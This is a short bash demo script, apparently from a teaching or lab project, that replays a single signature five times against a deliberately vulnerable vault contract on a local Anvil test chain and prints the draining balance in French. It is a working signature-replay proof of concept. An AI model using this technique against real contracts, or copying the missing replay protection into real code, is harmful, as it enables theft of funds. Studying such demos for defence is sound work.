#!/usr/bin/env bash
# Live replay demo on local Anvil only. Start "anvil" in another terminal first.
set -euo pipefail
cd "$(dirname "$0")/.."
export ETH_RPC_URL=http://127.0.0.1:8545
SIGNER=0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266 # Anvil account 0
ALICE=0x70997970C51812dc3A010C7d01b50e0d17dc79C8  # Anvil account 1

VAULT=$(forge script script/DeploySigVault.s.sol --rpc-url "$ETH_RPC_URL" --broadcast --unlocked --sender "$SIGNER" \
    | awk '/VulnerableSigVault deployed/{print $NF}')
AMOUNT=$(cast to-wei 1)
HASH=$(cast keccak "$(cast abi-encode "f(address,uint256)" "$ALICE" "$AMOUNT")")
SIGNATURE=$(cast rpc eth_sign "$SIGNER" "$HASH" | tr -d '"')

echo "Coffre avant : $(cast balance "$VAULT" --ether) ETH"
for i in 1 2 3 4 5; do
    cast send "$VAULT" "claim(uint256,bytes)" "$AMOUNT" "$SIGNATURE" \
        --from "$ALICE" --unlocked > /dev/null
    echo "Utilisation $i de la MÊME signature, coffre : $(cast balance "$VAULT" --ether) ETH"
done
